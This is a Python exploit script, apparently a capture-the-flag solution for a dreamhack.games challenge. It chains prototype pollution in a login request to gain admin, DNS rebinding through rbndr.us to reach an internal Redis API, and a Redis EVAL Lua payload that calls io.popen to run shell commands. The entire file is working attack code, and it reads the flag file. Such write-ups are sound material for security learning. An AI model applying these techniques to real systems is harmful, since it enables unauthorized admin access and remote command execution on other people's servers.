import requests
from time import sleep
import re

url = 'http://host3.dreamhack.games:16116/'
s = requests.Session()

creds = {
    'email': 'hacked@gmail.com',
    'user': 'hacked123',
    'pass': 'hacked123',
    'disp': 'hacked',
    'sex': 1
}

res = s.post(f"{url}/api/auth/register", json=creds)

# prototype pollution
payload = {
    **creds,
    "__proto__": {
        'user': {
            "isAdmin": True
        }
    }
}

res = s.post(f"{url}/api/auth/login", json=payload)

assert res.json()['c'] == 200
print("> Polluted admin")

token = res.json()['d']['accessToken']
print("> Token:", token)

# redis rce
cmd = 'cat /flag'

rce = """
local io = package.loadlib(
    '/usr/lib/x86_64-linux-gnu/liblua5.1.so.0',
    'luaopen_io'
)()

local p = io.popen('%s', 'r')
local output = p:read('*a')
p:close()

return output
""" % cmd

payload = {
    'command': 'EVAL',
    'key': rce,
    'value': '0'
}

REBIND_HOST = "01010101.7f000001.rbndr.us"
MAX_ATTEMPTS = 30

for i in range(MAX_ATTEMPTS):
    print(f"> Race attempt: {i + 1}/{MAX_ATTEMPTS}")

    res = s.post(f'{url}/api/http', headers={"Authorization": f"Bearer {token}"}, json={
        'url': f"http://{REBIND_HOST}:3000/api/redis",
        'body': payload,
        '__proto__': {'a': 'a'}
    })

    if res.json()['c'] == 200:
        flag = re.findall(r'(bisc2024{.+?})', res.text)[0].strip()
        print("Flag:", flag)

        break

    sleep(0.15)